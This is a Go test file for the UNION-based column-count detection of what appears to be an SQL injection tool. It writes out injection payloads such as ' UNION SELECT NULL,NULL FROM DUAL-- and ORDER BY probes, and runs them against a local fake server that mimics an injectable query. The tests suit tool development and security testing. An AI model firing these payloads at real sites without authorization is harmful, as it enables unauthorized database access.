package union

import (
	"context"
	"net/http"
	"net/http/httptest"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/SobhanYasami/sqlex/internal/config"
	"github.com/SobhanYasami/sqlex/internal/inject"
	"github.com/SobhanYasami/sqlex/internal/request"
)

func TestNullListWidth(t *testing.T) {
	for n, want := range map[int]string{
		0: "",
		1: "NULL",
		3: "NULL,NULL,NULL",
	} {
		if got := nullList(n); got != want {
			t.Errorf("nullList(%d) = %q, want %q", n, got, want)
		}
	}
}

// A bare SELECT is a syntax error on Oracle, so the padding needs a dummy
// FROM. Emitting the same payload for every back end is how a three-column
// Oracle target reports "no column count found".
func TestOracleUnionPayloadHasFromDual(t *testing.T) {
	got := UnionPayload("' ", "-- wXyW", "Oracle", 2)
	if got != "' UNION SELECT NULL,NULL FROM DUAL-- wXyW" {
		t.Fatalf("Oracle: got %q", got)
	}
	got = UnionPayload("' ", "-- wXyW", "MySQL", 2)
	if got != "' UNION SELECT NULL,NULL-- wXyW" {
		t.Fatalf("MySQL: got %q", got)
	}
}

func TestOrderByPayload(t *testing.T) {
	if got := orderByPayload("' ", "-- wXyW", 4); got != "' ORDER BY 4-- wXyW" {
		t.Fatalf("got %q", got)
	}
}

// The payload lands straight after the parameter's value, so an empty prefix
// still has to separate the two: "1" + "UNION SELECT ..." is "1UNION".
func TestEmptyPrefixStillSeparatesFromTheValue(t *testing.T) {
	if got := UnionPayload("", "-- ", "MySQL", 2); got != " UNION SELECT NULL,NULL-- " {
		t.Fatalf("union: got %q", got)
	}
	if got := orderByPayload("", "-- ", 2); got != " ORDER BY 2-- " {
		t.Fatalf("order by: got %q", got)
	}
	// A prefix that already ends in a space is not padded twice.
	if got := UnionPayload("') ", "-- ", "MySQL", 1); got != "') UNION SELECT NULL-- " {
		t.Fatalf("paren break-out: got %q", got)
	}
}

func TestCommentTerminatorDetection(t *testing.T) {
	for suffix, want := range map[string]bool{
		"-- wXyW":           true,
		" -- ":              true,
		"#":                 true,
		"/*":                true,
		"":                  false,
		" OR '04586'='4586": false,
	} {
		if got := hasCommentTerminator(suffix); got != want {
			t.Errorf("hasCommentTerminator(%q) = %v, want %v", suffix, got, want)
		}
	}
}

// fakeTarget stands in for a `SELECT a,b,c FROM products WHERE category='X'`
// that lets the DBMS error reach the response body.
func fakeTarget(cols int) *httptest.Server {
	unionRE := regexp.MustCompile(`(?i)UNION\s+SELECT\s+([A-Z, ]+?)(?:\s+FROM\s+DUAL)?(?:--.*)?$`)
	orderRE := regexp.MustCompile(`(?i)ORDER\s+BY\s+(\d+)`)
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		v := r.URL.Query().Get("category")
		fail := func() {
			w.WriteHeader(http.StatusInternalServerError)
			_, _ = w.Write([]byte("<h1>Internal Server Error</h1>" +
				"<p>You have an error in your SQL syntax; check the manual " +
				"that corresponds to your MySQL server version</p>"))
		}
		switch {
		case unionRE.MatchString(v):
			m := unionRE.FindStringSubmatch(v)
			if len(strings.Split(m[1], ",")) != cols {
				fail()
				return
			}
			_, _ = w.Write([]byte("<html><body>rows: gift, gift, gift, (null)</body></html>"))
		case orderRE.MatchString(v):
			n, _ := strconv.Atoi(orderRE.FindStringSubmatch(v)[1])
			if n > cols {
				fail()
				return
			}
			_, _ = w.Write([]byte("<html><body>rows: gift, gift, gift</body></html>"))
		default:
			_, _ = w.Write([]byte("<html><body>rows: gift, gift, gift</body></html>"))
		}
	}))
}

func detectAgainst(t *testing.T, srv *httptest.Server, backend string) *Result {
	t.Helper()
	cfg := config.DefaultConfig()
	cfg.URL = srv.URL + "/filter?category=Gifts"
	cfg.Timeout = 10 * time.Second
	rs := config.NewRunState()
	client, err := request.NewClient("", true, cfg.Timeout)
	if err != nil {
		t.Fatalf("client: %v", err)
	}
	res, err := Detect(context.Background(), cfg, rs, client, Ctx{
		Inject: inject.InjectCtx{
			URL:           cfg.URL,
			Parameter:     request.Parameter{Key: "category", Value: "Gifts"},
			InjectionType: "GET",
			Backend:       backend,
		},
		Base:    &request.HTTPResponse{StatusCode: 200},
		Prefix:  "' ",
		Suffix:  "-- wXyW",
		Backend: backend,
		MaxCols: 8,
	})
	if err != nil {
		t.Fatalf("Detect: %v", err)
	}
	return res
}

func TestDetectFindsColumnCount(t *testing.T) {
	srv := fakeTarget(3)
	defer srv.Close()

	res := detectAgainst(t, srv, "MySQL")
	if res.Count != 3 {
		t.Fatalf("Count = %d, want 3", res.Count)
	}
	if !res.Agree() {
		t.Errorf("ramps disagreed: union=%d orderby=%d", res.UnionCount, res.OrderByCount)
	}
	if res.NullList != "NULL,NULL,NULL" {
		t.Errorf("NullList = %q", res.NullList)
	}
	if !strings.Contains(res.Payload, "UNION SELECT NULL,NULL,NULL") {
		t.Errorf("Payload = %q", res.Payload)
	}
}

// The ramp must stop at the first width that parses. Continuing past it on a
// back end that pads short SELECTs would report the ceiling instead.
func TestDetectStopsAtFirstAcceptedWidth(t *testing.T) {
	srv := fakeTarget(2)
	defer srv.Close()

	res := detectAgainst(t, srv, "MySQL")
	if res.UnionCount != 2 {
		t.Fatalf("UnionCount = %d, want 2", res.UnionCount)
	}
	for _, p := range res.Probes {
		if strings.Contains(p.Payload, "UNION") && p.N > 2 {
			t.Errorf("probed width %d after concluding at 2", p.N)
		}
	}
}

// Nothing here is a SELECT the UNION can attach to; the probe has to say so
// rather than return the ceiling.
func TestDetectReportsNothingOnNonSelect(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusInternalServerError)
		_, _ = w.Write([]byte("You have an error in your SQL syntax near MySQL"))
	}))
	defer srv.Close()

	res := detectAgainst(t, srv, "MySQL")
	if res.Count != 0 {
		t.Fatalf("Count = %d, want 0", res.Count)
	}
}
